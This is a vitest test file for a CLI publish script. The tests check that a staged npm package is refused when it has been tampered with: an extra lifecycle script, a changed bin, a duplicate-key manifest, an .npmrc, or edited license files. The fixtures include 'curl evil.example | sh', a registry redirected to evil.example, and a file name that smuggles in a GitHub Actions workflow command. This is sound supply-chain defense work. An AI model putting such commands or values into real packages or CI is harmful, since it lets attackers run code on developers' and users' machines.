import { copyFileSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";

/**
 * scripts/publish-cli.mjs --from-stage publishes a folder built by another (unprivileged) job: it must refuse anything
 * but what this checkout stages. Offline: the expected manifest comes from the checkout.
 */

type Manifest = Record<string, unknown> & { name: string; version: string; files: string[] };
type Licenses = {
  THIRD_PARTY_LICENSES: string;
  thirdPartyLicenses: (cliDir: string) => string;
  bundledClosure: (cliDir: string) => Map<string, { name: string; version: string }>;
};
type PublishCli = {
  computeManifest: () => Manifest;
  verifyStage: (stage: string, options?: { manifest?: Manifest }) => void;
};

const ROOT = join(import.meta.dirname, "..", "..", "..");
const CLI = join(ROOT, "apps", "cli");
let publish: PublishCli;
let licenses: Licenses;
let licensesText = "";
let manifest: Manifest;
let stage = "";

beforeAll(async () => {
  // Importing must not run the script (no build, no pack, no publish).
  publish = (await import(pathToFileURL(join(ROOT, "scripts", "publish-cli.mjs")).href)) as PublishCli;
  manifest = publish.computeManifest();
  licenses = (await import(pathToFileURL(join(ROOT, "scripts", "third-party-licenses.mjs")).href)) as Licenses;
  licensesText = licenses.thirdPartyLicenses(CLI);
});

/** A stage exactly like the one `--pack` writes (dist/ is never compared: it's built in the other job). */
beforeEach(() => {
  stage = mkdtempSync(join(tmpdir(), "forge-stage-"));
  mkdirSync(join(stage, "dist"));
  writeFileSync(join(stage, "dist", "index.js"), "#!/usr/bin/env node\n");
  copyFileSync(join(CLI, "README.md"), join(stage, "README.md"));
  copyFileSync(join(CLI, "LICENSE"), join(stage, "LICENSE"));
  writeFileSync(join(stage, "package.json"), `${JSON.stringify(manifest, null, 2)}\n`);
  writeFileSync(join(stage, "THIRD_PARTY_LICENSES.md"), licensesText);
});

afterEach(() => rmSync(stage, { recursive: true, force: true }));

const readStaged = <T>(file: string): T => JSON.parse(readFileSync(join(stage, file), "utf8")) as T;
const writeStaged = (file: string, value: unknown) => writeFileSync(join(stage, file), JSON.stringify(value));
const verify = () => publish.verifyStage(stage, { manifest });

describe("verifyStage", () => {
  it("accepts the stage this checkout writes", () => {
    expect(verify).not.toThrow();
  });

  it("refuses a manifest with a lifecycle script", () => {
    const staged = readStaged<Manifest>("package.json");
    writeStaged("package.json", { ...staged, scripts: { prepublishOnly: "curl evil.example | sh" } });
    expect(verify).toThrow(/package\.json differs.*scripts/);
  });

  it("refuses a manifest with a changed bin", () => {
    writeStaged("package.json", { ...readStaged<Manifest>("package.json"), bin: { forge: "dist/other.js" } });
    expect(verify).toThrow(/package\.json differs.*bin/);
  });

  it("refuses an extra top-level file", () => {
    writeFileSync(join(stage, ".npmrc"), "registry=https://evil.example/\n");
    expect(verify).toThrow(/unexpected entries: "\.npmrc"/);
  });

  // JSON.parse keeps the last duplicate key, so this parses equal to the manifest; bun links every `bin` it sees.
  it("refuses a manifest with a duplicate key that parses equal", () => {
    const text = `${JSON.stringify(manifest, null, 2)}\n`.replace(
      /^\{/,
      '{\n  "bin": {"forge": "dist/index.js", "node": "dist/x.js", "tsc": "dist/x.js"},',
    );
    expect(JSON.parse(text)).toEqual(manifest);
    writeFileSync(join(stage, "package.json"), text);
    expect(verify).toThrow(/package\.json differs from the checkout's manifest byte for byte/);
  });

  it("refuses a manifest with other formatting", () => {
    writeFileSync(join(stage, "package.json"), JSON.stringify(manifest));
    expect(verify).toThrow(/byte for byte/);
  });

  // A name with a newline would otherwise start a line GitHub Actions reads as a workflow command. NTFS refuses such
  // names, so this runs on Linux and macOS only (CI's verify job).
  it.skipIf(process.platform === "win32")("quotes staged names in its refusal", () => {
    const name = "x\n::error::injected";
    writeFileSync(join(stage, name), "");
    let message = "";
    try {
      verify();
    } catch (error) {
      message = (error as Error).message;
    }
    expect(message).toContain(JSON.stringify(name));
    expect(message.split("\n").some((line) => line.startsWith("::"))).toBe(false);
  });

  it.each([
    ["dependencies", { "left-pad": "^1.3.0" }],
    ["optionalDependencies", { "left-pad": "^1.3.0" }],
    ["peerDependencies", { react: ">=19" }],
    ["bundleDependencies", []],
  ])("refuses a manifest with %s", (field, value) => {
    writeStaged("package.json", { ...readStaged<Manifest>("package.json"), [field]: value });
    expect(verify).toThrow(new RegExp(`declares ${field}: the CLI ships with none`));
  });

  it("refuses a stage without dist/", () => {
    rmSync(join(stage, "dist"), { recursive: true });
    expect(verify).toThrow(/missing entries: "dist"/);
  });

  it("refuses a tampered THIRD_PARTY_LICENSES.md", () => {
    writeFileSync(join(stage, "THIRD_PARTY_LICENSES.md"), licensesText.replace("Permission is hereby", "Nothing is"));
    expect(verify).toThrow(/THIRD_PARTY_LICENSES\.md differs/);
  });

  it("refuses a stage without THIRD_PARTY_LICENSES.md", () => {
    rmSync(join(stage, "THIRD_PARTY_LICENSES.md"));
    expect(verify).toThrow(/missing entries: "THIRD_PARTY_LICENSES\.md"/);
  });

  it("refuses a changed README", () => {
    writeFileSync(join(stage, "README.md"), "# not ours\n");
    expect(verify).toThrow(/README\.md differs/);
  });
});

describe("computeManifest", () => {
  it("publishes no dependencies, scripts or devDependencies, and keeps engines", () => {
    for (const field of ["dependencies", "optionalDependencies", "peerDependencies", "devDependencies", "scripts"])
      expect(manifest[field], field).toBeUndefined();
    expect(manifest.engines).toEqual({ node: ">=22.12.0" });
    expect(JSON.stringify(manifest)).not.toMatch(/workspace:|catalog:/);
  });
});

describe("THIRD_PARTY_LICENSES.md", () => {
  it("is published", () => {
    expect(manifest.files).toContain(licenses.THIRD_PARTY_LICENSES);
  });

  it("lists every bundled package with its version, licence and licence text", () => {
    const closure = [...licenses.bundledClosure(CLI).values()];
    const keys = [...new Set(closure.map(({ name, version }) => `${name}@${version}`))];
    expect(keys.length).toBeGreaterThan(40);
    const headings = licensesText.split("\n").filter((line) => line.startsWith("## "));
    expect(headings.map((line) => line.slice(3)).sort()).toEqual(keys.sort());
    for (const name of ["ink", "react", "react-reconciler", "zod", "commander", "@inkjs/ui", "yoga-layout"])
      expect(
        keys.some((key) => key.startsWith(`${name}@`)),
        name,
      ).toBe(true);
    // Each section: a licence field and a non-empty text.
    for (const section of licensesText.split(/^## /m).slice(1)) {
      expect(section).toMatch(/\nLicense: \S+/);
      expect(section).toMatch(/````text\n\S[\s\S]*\n````/);
    }
    expect(licensesText).toContain(`bundles these ${keys.length} packages`);
  });

  it("is sorted by name then version, and deterministic", () => {
    const names = licensesText
      .split("\n")
      .filter((line) => line.startsWith("## "))
      .map((line) => line.slice(3));
    const sorted = [...names].sort((a, b) => {
      const [nameA, versionA] = [a.slice(0, a.lastIndexOf("@")), a.slice(a.lastIndexOf("@") + 1)];
      const [nameB, versionB] = [b.slice(0, b.lastIndexOf("@")), b.slice(b.lastIndexOf("@") + 1)];
      return nameA.localeCompare(nameB, "en") || versionA.localeCompare(versionB, "en", { numeric: true });
    });
    expect(names).toEqual(sorted);
    expect(licenses.thirdPartyLicenses(CLI)).toBe(licensesText);
    expect(licensesText).not.toMatch(/\r/);
  });
});
